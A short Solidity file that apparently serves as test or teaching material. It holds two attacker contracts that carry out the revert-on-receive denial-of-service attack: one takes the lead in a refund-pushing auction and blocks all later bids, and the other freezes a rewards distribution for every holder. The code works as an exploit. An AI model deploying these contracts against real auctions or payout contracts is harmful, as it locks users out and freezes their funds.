// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IAuction {
    function bid() external payable;
}

interface IJoinable {
    function join() external;
}

/// @notice Attacker for the auction: bids once, then refuses every refund.
/// While it is the highest bidder, the vulnerable auction cannot accept any other bid.
contract RevertingBidder {
    function bid(address auction) external payable {
        IAuction(auction).bid{value: msg.value}();
    }

    receive() external payable {
        revert("I refuse refunds");
    }
}

/// @notice Attacker for the rewards contract: joins as a holder, then refuses every payment.
/// While it is in the list, the vulnerable distribute() reverts for everyone.
contract RevertingHolder {
    function join(address rewards) external {
        IJoinable(rewards).join();
    }

    receive() external payable {
        revert("I refuse payments");
    }
}
